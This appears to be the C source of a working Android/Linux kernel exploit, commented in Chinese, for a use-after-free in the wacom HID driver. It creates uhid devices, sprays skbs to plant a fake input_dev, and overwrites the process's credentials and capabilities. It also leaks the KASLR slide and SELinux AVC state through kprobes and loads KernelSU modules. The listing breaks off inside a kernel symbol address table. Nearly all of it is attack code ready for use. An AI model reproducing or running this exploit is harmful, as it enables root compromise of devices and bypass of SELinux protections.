#define main p6_ksu_original_main
/*
 * CVE-2026-99491 wacom HID sibling UAF 写 —— 端到端入口。
 *
 * 链：uhid 建 touch/pad 两个 input 设备并共享 wacom_shared → 销毁 touch
 * 制造 shared->touch_input 悬垂 → skb spray 回收成假 input_dev → pad 上报
 * SW_MUTE_DEVICE 把固定 8 字节词写到任意内核地址。
 *
 * 用途：
 *   --run   自包含模式，App 用。自己取 slide、算 selinux_avc、跑全链、
 *           加载 KSU 与 ksufd，最后按三态报结果。
 *   其余    手动模式，参数依次为 cred spray_n spread_ms avc_node avc_base
 *           slide ko_path ko_flags，调试用。
 *
 * 编译（不要加 -lpthread）：
 *   $cc -O2 -static -o xr99491 p6_ksu.c
 * 运行必须用 shell 身份（uid=2000），不能用 su -c 启动。
 */

#define _GNU_SOURCE

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <sys/syscall.h>
#include <elf.h>
#include <linux/uhid.h>

#define WACOM_VID   0x056a
#define PID_TOUCH   0x1101
#define PID_PAD     0x1102
#define PHYS_PAIR   "uhidpair/99"

#define TRACE_DIR   "/sys/kernel/tracing"
#define SELINUX_ENFORCE "/sys/fs/selinux/enforce"

/*
 * 变体相关的东西全部走编译期宏，换管理器时只改 -D，不动代码。
 * App 侧按 KsuVariant 逐分支编译。
 */
#ifndef KSU_DISPLAY_NAME
#define KSU_DISPLAY_NAME "KernelSU"
#endif
#ifndef KSU_MODULE_PATH
#define KSU_MODULE_PATH "/data/local/tmp/kernelsu-violin.ko"
#endif
#ifndef KSUFD_MODULE_PATH
#define KSUFD_MODULE_PATH "/data/local/tmp/ksufd.ko"
#endif

/*
 * 管理器 uid 传 0：主链路是影子表接管 dispatcher，KSU 自己用 is_uid_manager()
 * 判断谁是管理器，不依赖这里的值。填 0 时 ksufd 不挂 setresuid 那条备用探针。
 */
#ifndef KSU_MANAGER_UID
#define KSU_MANAGER_UID 0U
#endif

/* AVC 段的写失手重试轮数 */
#define AVC_ATTEMPTS 3

/* 运行时以 argv 为准，宏只当默认值 */
static const char *ksu_module_path = KSU_MODULE_PATH;
static const char *ksufd_module_path = KSUFD_MODULE_PATH;

/*
 * 载荷走密文下发时，模块不在磁盘上，而是由 xrload 解密进 memfd 后把
 * /proc/self/fd/N 塞进环境变量。这里给文件路径一个更高优先级的来源，
 * 免得为了换路径再去改一串 argv 位置。
 */
static void pick_env_paths(void) {
    const char *e;

    e = getenv("XRING_MODULE_PATH");
    if (e && *e) ksu_module_path = e;
    e = getenv("XRING_KSUFD_PATH");
    if (e && *e) ksufd_module_path = e;
}

/*
 * sys_enter handler 命中后把 syscallno 改成空槽，再靠 sys_call_table 上的
 * dispatcher 接管。那张表在 .rodata，本机写不进去，所以要么清 funcs 让
 * __DO_TRACE 整段跳过，要么用 ksufd 的影子表替掉 table 指针。
 */
#define LINK_TRACEPOINT_SYS_ENTER UINT64_C(0xffffffc082866c38)
#define LINK_TRACEPOINT_FUNCS_OFF UINT64_C(0x38)
/* ksys_write+0x0 之后那条 lr 的相对位置，用来反推 KASLR slide */
#define LINK_KSYS_WRITE_LR UINT64_C(0xffffffc080176ad4)
#define LINK_SELINUX_AVC UINT64_C(0xffffffc082957e10)
/* finit_module 的 flags：0 正常，2 = MODULE_INIT_IGNORE_VERMAGIC */
static int ksu_finit_flags;

/* 置 1 时 try_enforce 成功后不回写 "1"，把 permissive 窗口留给后续步骤 */
static int enforce_keep_permissive;

/* 三态结果，末尾统一汇报 */
#define KSU_STATE_READY   0
#define KSU_STATE_PARTIAL 1
#define KSU_STATE_FAIL   (-1)
static int ksu_state = KSU_STATE_FAIL;

/* 6.18.21 BTF 实测偏移 */
#define OFF_EVBIT      0x28
#define OFF_SWBIT      0xc8
#define OFF_SW         0x1c0
#define OFF_NUM_VALS   0x5e8
#define OFF_MAX_VALS   0x5ec
#define OFF_VALS       0x5f0
#define OFF_INHIBITED  0x618

/* task_struct / cred 偏移 */
#define OFF_TASK_CRED  0x908
#define OFF_CRED_EUID  0x18
#define OFF_CRED_SGID  0x14
#define OFF_CRED_EGID  0x1c
#define OFF_CRED_CAP_PERMITTED  0x38
#define OFF_CRED_CAP_EFFECTIVE  0x40
#define OFF_CRED_CAP_BSET       0x48

/* 补射序列：每轮一次独立 UAF，身份在前、caps 在后 */
static const struct {
    unsigned int off;
    const char *name;
} targets[] = {
    { OFF_CRED_SGID,          "sgid/euid" },
    { OFF_CRED_EGID,          "egid/fsuid" },
    { OFF_CRED_CAP_PERMITTED, "cap_permitted" },
    { OFF_CRED_CAP_EFFECTIVE, "cap_effective" },
    { OFF_CRED_CAP_BSET,      "cap_bset" },
};
#define N_TARGETS ((int)(sizeof(targets) / sizeof(targets[0])))

#define SPRAY_LEN      1664UL
#define SPRAY_PAIRS    24

static int spray_fd[SPRAY_PAIRS][2];

static const unsigned char rdesc_touch[] = {
    0x05, 0x0d,
    0x09, 0x04,
    0xa1, 0x01,
    0x85, 0x01,
    0x05, 0x0d,
    0x09, 0x22,
    0xa1, 0x00,
    0x09, 0x42,
    0x15, 0x00,
    0x25, 0x01,
    0x75, 0x01,
    0x95, 0x01,
    0x81, 0x02,
    0x09, 0x32,
    0x15, 0x00, 0x25, 0x01,
    0x75, 0x01, 0x95, 0x01,
    0x81, 0x02,
    0x05, 0x01,
    0x09, 0x30,
    0x16, 0x01, 0x00,
    0x26, 0xff, 0x7f,
    0x75, 0x10,
    0x95, 0x01,
    0x81, 0x02,
    0x09, 0x31,
    0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01,
    0x81, 0x02,
    0xc0,
    0xc0
};

static const unsigned char rdesc_pad[] = {
    0x05, 0x0d,
    0x09, 0x01,
    0xa1, 0x01,
    0x85, 0x02,
    0x05, 0x0d,
    0x09, 0x39,
    0xa1, 0x00,
    0x06, 0x0d, 0xff,
    0x0a, 0x54, 0x04,
    0x15, 0x00,
    0x25, 0x01,
    0x75, 0x01,
    0x95, 0x01,
    0x81, 0x02,
    0x0a, 0x95, 0x09,
    0x15, 0x00, 0x25, 0x01,
    0x75, 0x01, 0x95, 0x01,
    0x81, 0x02,
    0xc0,
    0xc0
};

static void phase(const char *tag)
{
    printf("PHASE %s\n", tag);
    fflush(stdout);
}

/* append=0 用 O_TRUNC（清空 trace 必须这样），append=1 用 O_APPEND */
static int trace_write(const char *path, const char *text, int append)
{
    int flags = O_WRONLY | O_CLOEXEC | (append ? O_APPEND : O_TRUNC);
    size_t len = strlen(text);
    int fd = open(path, flags);

    if (fd < 0)
        return -1;
    if (write(fd, text, len) != (ssize_t)len) {
        close(fd);
        return -1;
    }
    close(fd);
    return 0;
}

/*
 * 用 kprobe 读 ksys_write 的 lr 反推 KASLR slide。
 * fetchargs 打出来的是原始十六进制值，不受 kptr_restrict 影响；uid=2000 下
 * 这是唯一能拿到 slide 的通道，所以 App 模式必须自己算，不能外面传。
 */
static unsigned long long read_slide(void)
{
    char line[512];
    unsigned long long lr = 0;
    FILE *f;
    int fd;

    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);
    trace_write(TRACE_DIR "/trace", "", 0);
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vlnwr\n", 1);
    if (trace_write(TRACE_DIR "/kprobe_events",
                    "p:irq/vlnwr ksys_write lr=%x30\n", 1) < 0) {
        fprintf(stderr, "[-] 挂 slide 探针失败\n");
        return 0;
    }
    trace_write(TRACE_DIR "/events/irq/enable", "1\n", 0);
    trace_write(TRACE_DIR "/tracing_on", "1\n", 0);

    /* 多触发几次，单次可能落在别的 CPU 上没被抓到 */
    fd = open("/dev/null", O_WRONLY | O_CLOEXEC);
    if (fd >= 0) {
        int i;

        for (i = 0; i < 4; i++)
            (void)!write(fd, "x", 1);
        close(fd);
    }
    usleep(150 * 1000);

    trace_write(TRACE_DIR "/tracing_on", "0\n", 0);
    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);

    f = fopen(TRACE_DIR "/trace", "re");
    if (f) {
        while (fgets(line, sizeof(line), f)) {
            char *p = strstr(line, "vlnwr:");

            if (!p)
                continue;
            p = strstr(p, "lr=0x");
            if (p) {
                lr = strtoull(p + 5, NULL, 16);
                break;
            }
        }
        fclose(f);
    }
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vlnwr\n", 1);

    if (!lr)
        return 0;
    /* 无符号减法自动回绕，不需要额外掩码 */
    return lr - LINK_KSYS_WRITE_LR;
}

/*
 * 两次改名：第一跳登记标记，第二跳的 $comm 才是该标记，据此在 trace 里
 * 锁定本进程那一条记录。
 */
static unsigned long long read_self_cred(void)
{
    char line[512];
    unsigned long long cred = 0;
    FILE *f;

    prctl(PR_SET_NAME, "p3probe", 0, 0, 0);
    usleep(60 * 1000);
    prctl(PR_SET_NAME, "p3cred", 0, 0, 0);
    usleep(60 * 1000);

    f = fopen(TRACE_DIR "/trace", "r");
    if (!f) {
        fprintf(stderr, "读 trace 失败: %s\n", strerror(errno));
        return 0;
    }
    while (fgets(line, sizeof(line), f)) {
        char *tag = strstr(line, "comm=\"p3probe\"");
        char *p;

        if (!tag)
            continue;
        p = strstr(line, "cred=0x");
        if (!p)
            continue;
        cred = strtoull(p + 7, NULL, 16);
        break;
    }
    fclose(f);
    return cred;
}

static void try_enforce(void);

/*
 * 一次 AVC 观测：返回 ssid、avd 指针，以及 avc_denied 当时看到的 avd->flags。
 * SID 每次开机都可能不同，hash 不能写死；flags 用来判断节点写入是否真的生效。
 */
struct avc_state {
    unsigned int ssid;
    unsigned long long avd;
    unsigned int flags;
};

static struct avc_state probe_avc_state(const char *tag)
{
    struct avc_state st = { 0, 0, 0 };
    char line[512];
    char pat[64];
    FILE *f;

    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vden\n", 1);
    if (trace_write(TRACE_DIR "/kprobe_events",
                    "p:irq/vden avc_denied ssid=$arg1:u32 req=$arg4:u32 "
                    "avd=$stack0:x64 fl=+0x10($stack0):u32 comm=$comm:string\n", 1) < 0) {
        fprintf(stderr, "挂 avc 探针失败\n");
        return st;
    }
    trace_write(TRACE_DIR "/trace", "", 0);
    trace_write(TRACE_DIR "/events/irq/enable", "1\n", 0);
    trace_write(TRACE_DIR "/tracing_on", "1\n", 0);

    prctl(PR_SET_NAME, tag, 0, 0, 0);
    usleep(60 * 1000);
    /* 目的只在于让内核记一条 AVC 决策，失败正是预期 */
    try_enforce();

    f = fopen(TRACE_DIR "/trace", "r");
    if (!f) {
        fprintf(stderr, "读 trace 失败: %s\n", strerror(errno));
        return st;
    }
    snprintf(pat, sizeof(pat), "comm=\"%s\"", tag);
    while (fgets(line, sizeof(line), f)) {
        char *p;

        if (!strstr(line, pat))
            continue;
        if (!strstr(line, "req=128"))
            continue;
        p = strstr(line, "ssid=");
        if (!p)
            continue;
        st.ssid = (unsigned int)strtoul(p + 5, NULL, 10);
        p = strstr(line, "avd=0x");
        if (p)
            st.avd = strtoull(p + 6, NULL, 16);
        p = strstr(line, "fl=");
        if (p)
            st.flags = (unsigned int)strtoul(p + 3, NULL, 10);
        break;
    }
    fclose(f);
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vden\n", 1);
    return st;
}

/*
 * 读 AVC 哈希槽里 (ssid=本进程, tsid=SECINITSID_SECURITY, tclass=SECCLASS_SECURITY)
 * 那条决策的节点地址。hash 由 (ssid ^ (tsid<<2) ^ (tclass<<4)) & 511 算出，
 * 槽首指针落在 selinux_avc + 0x8 + hash*8。
 * 调用前必须先触发一次该决策，否则槽是空的。
 */
static unsigned long long read_avc_node(unsigned int ssid)
{
    char line[512];
    char probe[256];
    unsigned long long node = 0;
    unsigned int hash = (ssid ^ (2u << 2) ^ (1u << 4)) & 511u;
    unsigned long long offs = 0x8 + (unsigned long long)hash * 8;
    FILE *f;

    printf("[*] ssid=%u  hash=%u  slot=selinux_avc+0x%llx\n", ssid, hash, offs);

    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vavc\n", 1);
    snprintf(probe, sizeof(probe),
             "p:irq/vavc __set_task_comm n=@selinux_avc+0x%llx:x64 comm=$comm:string\n", offs);
    if (trace_write(TRACE_DIR "/kprobe_events", probe, 1) < 0) {
        fprintf(stderr, "挂 avc 槽探针失败\n");
        return 0;
    }
    trace_write(TRACE_DIR "/events/irq/enable", "1\n", 0);
    trace_write(TRACE_DIR "/tracing_on", "1\n", 0);

    prctl(PR_SET_NAME, "p3avc1", 0, 0, 0);
    usleep(60 * 1000);
    prctl(PR_SET_NAME, "p3avc2", 0, 0, 0);
    usleep(60 * 1000);

    f = fopen(TRACE_DIR "/trace", "r");
    if (!f) {
        fprintf(stderr, "读 trace 失败: %s\n", strerror(errno));
        return 0;
    }
    while (fgets(line, sizeof(line), f)) {
        char *tag = strstr(line, "comm=\"p3avc1\"");
        char *p;

        if (!tag)
            continue;
        p = strstr(line, "n=0x");
        if (!p)
            continue;
        node = strtoull(p + 2, NULL, 16);
        /*
         * hlist_add_head_rcu(&node->list, ...) 挂进槽里的是 &node->list，
         * 而 list 在 avc_node 内偏移 0x28，所以槽里存的是节点 + 0x28，
         * 必须回退才是节点起始地址。
         */
        if (node)
            node -= 0x28;
        break;
    }
    fclose(f);
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vavc\n", 1);
    return node;
}

static int uhid_open(void)
{
    int fd = open("/dev/uhid", O_RDWR | O_CLOEXEC);

    if (fd < 0)
        fprintf(stderr, "打不开 /dev/uhid: %s (errno=%d)\n",
                strerror(errno), errno);
    return fd;
}

static int uhid_create(int fd, const char *name, unsigned short pid,
                       const char *phys, const unsigned char *rd, size_t rdlen)
{
    struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    snprintf((char *)ev.u.create2.name, sizeof(ev.u.create2.name), "%s", name);
    ev.u.create2.bus     = BUS_USB;
    ev.u.create2.vendor  = WACOM_VID;
    ev.u.create2.product = pid;
    snprintf((char *)ev.u.create2.phys, sizeof(ev.u.create2.phys), "%s", phys);

    if (rdlen > sizeof(ev.u.create2.rd_data)) {
        fprintf(stderr, "rdesc 超长: %zu\n", rdlen);
        return -1;
    }
    memcpy(ev.u.create2.rd_data, rd, rdlen);
    ev.u.create2.rd_size = (unsigned short)rdlen;

    if (write(fd, &ev, sizeof(ev)) < 0) {
        fprintf(stderr, "UHID_CREATE2(%s) 失败: %s (errno=%d)\n",
                name, strerror(errno), errno);
        return -1;
    }
    return 0;
}

static int uhid_report(int fd, const unsigned char *data, size_t n)
{
    struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = (unsigned short)n;
    memcpy(ev.u.input2.data, data, n);
    if (write(fd, &ev, sizeof(ev)) < 0) {
        fprintf(stderr, "UHID_INPUT2 失败: %s (errno=%d)\n",
                strerror(errno), errno);
        return -1;
    }
    return 0;
}

static void uhid_destroy(int fd)
{
    struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_DESTROY;
    (void)write(fd, &ev, sizeof(ev));
    close(fd);
}

static int spray_setup(void)
{
    int rcv = 1048576;

    for (int p = 0; p < SPRAY_PAIRS; p++) {
        spray_fd[p][0] = spray_fd[p][1] = -1;
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray_fd[p]) < 0) {
            perror("socketpair");
            return -1;
        }
        for (int e = 0; e < 2; e++) {
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
        }
    }
    return 0;
}

static long spray_fire(long n, const unsigned char *buf)
{
    cpu_set_t saved, one;
    long sent = 0;

    if (sched_getaffinity(0, sizeof(saved), &saved) < 0)
        return -1;

    long per_cpu = n / 8;

    for (int c = 0; c < 8; c++) {
        if (!CPU_ISSET(c, &saved))
            continue;
        CPU_ZERO(&one);
        CPU_SET(c, &one);
        sched_setaffinity(0, sizeof(one), &one);
        for (long i = 0; i < per_cpu; i++) {
            int p = (int)(i % SPRAY_PAIRS);

            if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN) {
                perror("spray write");
                sched_setaffinity(0, sizeof(saved), &saved);
                return -1;
            }
            sent++;
        }
    }
    sched_setaffinity(0, sizeof(saved), &saved);
    return sent;
}

static int spray_spread(long n, long ms, const unsigned char *buf)
{
    const long chunk = 384;
    long chunks = (n + chunk - 1) / chunk;
    long gap_us = chunks > 1 ? ms * 1000 / (chunks - 1) : 0;

    if (gap_us < 1000)
        gap_us = 1000;
    for (long c = 0; c < chunks; c++) {
        long k = (c == chunks - 1) ? n - chunk * (chunks - 1) : chunk;

        if (k > 0 && spray_fire(k, buf) < 0)
            return -1;
        if (c < chunks - 1)
            usleep((useconds_t)gap_us);
    }
    return 0;
}

/* 收掉上一轮 spray 的 skb，否则下一次分不到新的 kmalloc-2k */
static void spray_drain(void)
{
    unsigned char tmp[4096];
    long freed = 0;

    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][1] < 0)
            continue;
        for (;;) {
            ssize_t n = recv(spray_fd[p][1], tmp, sizeof(tmp), MSG_DONTWAIT);

            if (n <= 0)
                break;
            freed++;
        }
    }
    if (freed)
        printf("[*] drain 收掉 %ld 个 skb\n", freed);
}

/*
 * mode 0：开关词 {EV_SW, SW_MUTE_DEVICE, 0} = 05 00 0e 00 00 00 00 00
 * mode 1：8 个零字节。EV_SW 被 swbit=0 丢掉，只剩 input_sync 的
 *         SYN_REPORT 词；num_vals 停在 0，不会触发 input_pass_values。
 * mode 2：开关词 {EV_SW, SW_MUTE_DEVICE, 1} = 05 00 0e 00 01 00 00 00
 *         sw 位必须预置 0，否则 !!test_bit != value 不成立会被丢掉。
 */
static void build_fake_dev(unsigned char *buf, size_t len,
                           unsigned long long vals_target, int mode)
{
    unsigned long long evbit = (mode == 1) ? 0x21ULL : 0x20ULL;
    unsigned long long swbit = (mode == 1) ? 0ULL : (1ULL << 14);
    unsigned long long sw_state = (mode == 2) ? 0ULL : (1ULL << 14);
    unsigned int num_vals = 0;
    unsigned int max_vals = 0x1000;
    unsigned int inhibited = 0;

    memset(buf, 0, len);
    memcpy(buf + OFF_EVBIT, &evbit, 8);
    memcpy(buf + OFF_SWBIT, &swbit, 8);
    if (mode != 1)
        memcpy(buf + OFF_SW, &sw_state, 8);
    memcpy(buf + OFF_NUM_VALS, &num_vals, 4);
    memcpy(buf + OFF_MAX_VALS, &max_vals, 4);
    memcpy(buf + OFF_VALS, &vals_target, 8);
    memcpy(buf + OFF_INHIBITED, &inhibited, 4);
}

static void dump_caps(void)
{
    FILE *f = fopen("/proc/self/status", "r");
    char line[256];

    if (!f) {
        perror("/proc/self/status");
        return;
    }
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "Uid:", 4) || !strncmp(line, "Gid:", 4) ||
            !strncmp(line, "CapInh:", 7) || !strncmp(line, "CapPrm:", 7) ||
            !strncmp(line, "CapEff:", 7) || !strncmp(line, "CapBnd:", 7) ||
            !strncmp(line, "CapAmb:", 7))
            printf("%s", line);
    }
    fclose(f);
}


/* ---------------- P6：KSU 模块加载 ---------------- */

/* 运行时 slide；打补丁时每条符号地址都加它 */
static unsigned long long kernel_slide;

/*
 * violin 6.18.21-abogki553682993 的 UND 符号链接地址。
 * 运行时统一加 kernel_slide，把每条 UND 的 st_value 改成绝对地址。
 * 表由 98260 的 ksu_symbols.inc 里 v2 段抽取而来。
 */
struct ksu_symbol {
    const char *name;
    uint64_t link;
};

static const struct ksu_symbol ksu_symbols_v2[] = {
    {"___ratelimit", UINT64_C(0xffffffc0801c71bc)},
    {"__alloc_pages_noprof", UINT64_C(0xffffffc0801a8168)},
    {"__arch_copy_from_user", UINT64_C(0xffffffc080222dc0)},
    {"__arch_copy_to_user", UINT64_C(0xffffffc080228740)},
    {"__arm64_sys_close", UINT64_C(0xffffffc080792134)},
    {"__arm64_sys_setns", UINT64_C(0xffffffc08055ebb4)},
    {"__check_object_size", UINT64_C(0xffffffc080115194)},
    {"__copy_overflow", UINT64_C(0xffffffc0803d999c)},
    {"__cpu_online_mask", UINT64_C(0xffffffc0826abf28)},
    {"__fortify_panic", UINT64_C(0xffffffc08004b2dc)},
    {"__free_pages", UINT64_C(0xffffffc0801cf330)},
    {"__hashtab_insert", UINT64_C(0xffffffc080938c80)},
    {"__init_waitqueue_head", UINT64_C(0xffffffc0801b6298)},
    {"__kmalloc_cache_noprof", UINT64_C(0xffffffc0801b3a2c)},
    {"__kmalloc_noprof", UINT64_C(0xffffffc0801b429c)},
    {"__kvmalloc_node_noprof", UINT64_C(0xffffffc0801b4764)},
    {"__list_add_valid_or_report", UINT64_C(0xffffffc080051a3c)},
    {"__list_del_entry_valid_or_report", UINT64_C(0xffffffc080113718)},
    {"__mutex_init", UINT64_C(0xffffffc0801b690c)},
    {"__num_online_cpus", UINT64_C(0xffffffc0826abf50)},
    {"__put_cred", UINT64_C(0xffffffc080280c30)},
    {"__put_task_struct_rcu_cb", UINT64_C(0xffffffc0802a0a78)},
    {"__rcu_read_lock", UINT64_C(0xffffffc080111aec)},
    {"__rcu_read_unlock", UINT64_C(0xffffffc080111b08)},
    {"__set_fixmap", UINT64_C(0xffffffc0803928a8)},
    {"__stack_chk_fail", UINT64_C(0xffffffc081310f9c)},
    {"__task_pid_nr_ns", UINT64_C(0xffffffc080169c84)},
    {"__tracepoint_sys_enter", UINT64_C(0xffffffc082866c38)},
    {"__wake_up", UINT64_C(0xffffffc080163e00)},
    {"__warn_printk", UINT64_C(0xffffffc08004e9d0)},
    {"_copy_to_iter", UINT64_C(0xffffffc080140c8c)},
    {"_find_first_bit", UINT64_C(0xffffffc08011af48)},
    {"_find_next_bit", UINT64_C(0xffffffc08011b608)},
    {"_printk", UINT64_C(0xffffffc0801a6ec4)},
    {"_raw_read_lock", UINT64_C(0xffffffc081321584)},
    {"_raw_read_unlock", UINT64_C(0xffffffc081321728)},
    {"_raw_spin_lock", UINT64_C(0xffffffc081321198)},
    {"_raw_spin_lock_irq", UINT64_C(0xffffffc0813212a0)},
    {"_raw_spin_lock_irqsave", UINT64_C(0xffffffc081321204)},
    {"_raw_spin_unlock", UINT64_C(0xffffffc08132138c)},
    {"_raw_spin_unlock_irq", UINT64_C(0xffffffc081321434)},
    {"_raw_spin_unlock_irqrestore", UINT64_C(0xffffffc0813213d8)},
    {"_raw_write_lock_irq", UINT64_C(0xffffffc081321a38)},
    {"_raw_write_unlock_irq", UINT64_C(0xffffffc081321b90)},
    {"abort_creds", UINT64_C(0xffffffc0800ace20)},
    {"alloc_uid", UINT64_C(0xffffffc080476338)},
    {"alt_cb_patch_nops", UINT64_C(0xffffffc08131456c)},
    {"anon_inode_create_getfile", UINT64_C(0xffffffc0800acf70)},
    {"anon_inode_getfile", UINT64_C(0xffffffc0801b6420)},
    {"arm64_use_ng_mappings", UINT64_C(0xffffffc0826abe0c)},
    {"avc_has_perm", UINT64_C(0xffffffc080196e94)},
    {"avc_ss_reset", UINT64_C(0xffffffc08092f3dc)},
    {"avtab_alloc", UINT64_C(0xffffffc080939e10)},
    {"avtab_destroy", UINT64_C(0xffffffc080939d40)},
    {"avtab_insert_nonunique", UINT64_C(0xffffffc080939a60)},
    {"avtab_search_node", UINT64_C(0xffffffc08011b3d4)},
    {"avtab_search_node_next", UINT64_C(0xffffffc08011ae20)},
    {"bcmp", UINT64_C(0xffffffc080199bc0)},
    {"bin2hex", UINT64_C(0xffffffc080a1db5c)},
    {"caches_clean_inval_pou", UINT64_C(0xffffffc080294c64)},
    {"call_rcu", UINT64_C(0xffffffc0801136f0)},
    {"change_pid", UINT64_C(0xffffffc0800c3dc8)},
    {"commit_creds", UINT64_C(0xffffffc0802bb708)},
    {"cond_compute_av", UINT64_C(0xffffffc08011b36c)},
    {"copy_from_user_nofault", UINT64_C(0xffffffc0804434fc)},
    {"copy_to_kernel_nofault", UINT64_C(0xffffffc08046c8a4)},
    {"copy_to_user_nofault", UINT64_C(0xffffffc08071f168)},
    {"crypto_alloc_shash", UINT64_C(0xffffffc08005fdc0)},
    {"crypto_destroy_tfm", UINT64_C(0xffffffc0800e9c0c)},
    {"crypto_shash_digest", UINT64_C(0xffffffc0800e9e14)},
    {"current_is_single_threaded", UINT64_C(0xffffffc08006072c)},
    {"d_path", UINT64_C(0xffffffc08011f050)},
    {"dcache_clean_inval_poc", UINT64_C(0xffffffc080294e18)},
    {"dentry_open", UINT64_C(0xffffffc080430968)},
    {"dentry_open_nonotify", UINT64_C(0xffffffc0807916b0)},
    {"down_read", UINT64_C(0xffffffc08131c144)},
    {"down_write", UINT64_C(0xffffffc08131c79c)},
    {"ebitmap_contains", UINT64_C(0xffffffc080198c88)},
    {"ebitmap_destroy", UINT64_C(0xffffffc0801ae934)},
    {"ebitmap_equal", UINT64_C(0xffffffc080199ea8)},
    {"ebitmap_get_bit", UINT64_C(0xffffffc080198c20)},
    {"ebitmap_set_bit", UINT64_C(0xffffffc08022bf64)},
    {"ext4_unregister_sysfs", UINT64_C(0xffffffc08084ff94)},
    {"fd_install", UINT64_C(0xffffffc0801290c4)},
    {"fget", UINT64_C(0xffffffc08017d788)},
    {"filp_close", UINT64_C(0xffffffc0802a4564)},
    {"filp_open", UINT64_C(0xffffffc080791924)},
    {"find_pid_ns", UINT64_C(0xffffffc0800cf6c0)},
    {"find_task_by_vpid", UINT64_C(0xffffffc0801369a8)},
    {"find_vpid", UINT64_C(0xffffffc08023cca8)},
    {"finish_wait", UINT64_C(0xffffffc080130800)},
    {"fput", UINT64_C(0xffffffc08017cf94)},
    {"free_pids", UINT64_C(0xffffffc080317838)},
    {"free_uid", UINT64_C(0xffffffc080281374)},
    {"fsnotify_add_mark", UINT64_C(0xffffffc0807c83f4)},
    {"fsnotify_alloc_group", UINT64_C(0xffffffc0802d9d6c)},
    {"fsnotify_destroy_mark", UINT64_C(0xffffffc08038107c)},
    {"fsnotify_init_mark", UINT64_C(0xffffffc0803d3c38)},
    {"fsnotify_put_group", UINT64_C(0xffffffc080380b50)},
    {"fsnotify_put_mark", UINT64_C(0xffffffc0803817f4)},
    {"generic_file_llseek", UINT64_C(0xffffffc08034f0e0)},
    {"get_pid_task", UINT64_C(0xffffffc0801b82c8)},
    {"get_task_cred", UINT64_C(0xffffffc080071b54)},
    {"get_unused_fd_flags", UINT64_C(0xffffffc08011bb64)},
    {"groups_alloc", UINT64_C(0xffffffc080562aa8)},
    {"groups_free", UINT64_C(0xffffffc080280ebc)},
    {"groups_sort", UINT64_C(0xffffffc080562b78)},
    {"ihold", UINT64_C(0xffffffc0801b64c0)},
    {"init_mm", UINT64_C(0xffffffc082785c40)},
    {"init_pid_ns", UINT64_C(0xffffffc0826d2270)},
    {"init_task", UINT64_C(0xffffffc0826bf240)},
    {"init_wait_entry", UINT64_C(0xffffffc08027aeec)},
    {"iput", UINT64_C(0xffffffc0802036f0)},
    {"iterate_dir", UINT64_C(0xffffffc08037edb4)},
    {"kallsyms_lookup", UINT64_C(0xffffffc0805f4e44)},
    {"kallsyms_lookup_name", UINT64_C(0xffffffc0805f4820)},
    {"kallsyms_lookup_size_offset", UINT64_C(0xffffffc0805f4d38)},
    {"kallsyms_on_each_symbol", UINT64_C(0xffffffc0805f4b14)},
    {"kasan_flag_enabled", UINT64_C(0xffffffc082946438)},
    {"kasprintf", UINT64_C(0xffffffc080087508)},
    {"kern_path", UINT64_C(0xffffffc08038a7a4)},
    {"kernel_read", UINT64_C(0xffffffc08039022c)},
    {"kernel_write", UINT64_C(0xffffffc080792a40)},
    {"kfree", UINT64_C(0xffffffc080119b3c)},
    {"kick_all_cpus_sync", UINT64_C(0xffffffc080392874)},
    {"kmalloc_caches", UINT64_C(0xffffffc081a24418)},
    {"kmemdup_noprof", UINT64_C(0xffffffc0803b26c0)},
    {"kmemdup_nul", UINT64_C(0xffffffc080298418)},
    {"kobject_del", UINT64_C(0xffffffc08130417c)},
    {"krealloc_node_align_noprof", UINT64_C(0xffffffc08042d1d8)},
    {"kstrdup", UINT64_C(0xffffffc08032c5cc)},
    {"kstrtouint", UINT64_C(0xffffffc08037a588)},
    {"kstrtoull", UINT64_C(0xffffffc08037a608)},
    {"ksys_unshare", UINT64_C(0xffffffc08037f2b8)},
    {"ktime_get", UINT64_C(0xffffffc080149c50)},
    {"kvfree", UINT64_C(0xffffffc080155480)},
    {"kvfree_call_rcu", UINT64_C(0xffffffc080155050)},
    {"kvrealloc_node_align_noprof", UINT64_C(0xffffffc080756c6c)},
    {"mem_alloc_profiling_key", UINT64_C(0xffffffc082960d00)},
    {"memchr", UINT64_C(0xffffffc08025bff4)},
    {"memcpy", UINT64_C(0xffffffc0812fb5ac)},
    {"memset", UINT64_C(0xffffffc080481c08)},
    {"memstart_addr", UINT64_C(0xffffffc081a1cb90)},
    {"mls_compute_context_len", UINT64_C(0xffffffc0803b3e84)},
    {"mls_context_to_sid", UINT64_C(0xffffffc08022bd4c)},
    {"mls_sid_to_context", UINT64_C(0xffffffc0803b3bc8)},
    {"mntns_operations", UINT64_C(0xffffffc0813b65f0)},
    {"module_put", UINT64_C(0xffffffc0801bcd24)},
    {"mutex_lock", UINT64_C(0xffffffc0813195dc)},
    {"mutex_lock_interruptible", UINT64_C(0xffffffc081319c34)},
    {"mutex_unlock", UINT64_C(0xffffffc0813196c0)},
    {"noop_llseek", UINT64_C(0xffffffc080792510)},
